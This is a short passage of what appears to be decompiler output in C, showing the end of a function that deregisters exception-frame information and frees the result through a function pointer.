  uVar1 = __deregister_frame_info_bases_part_0();
  (*(code *)PTR_free_004a534c)(uVar1);
  return;
}
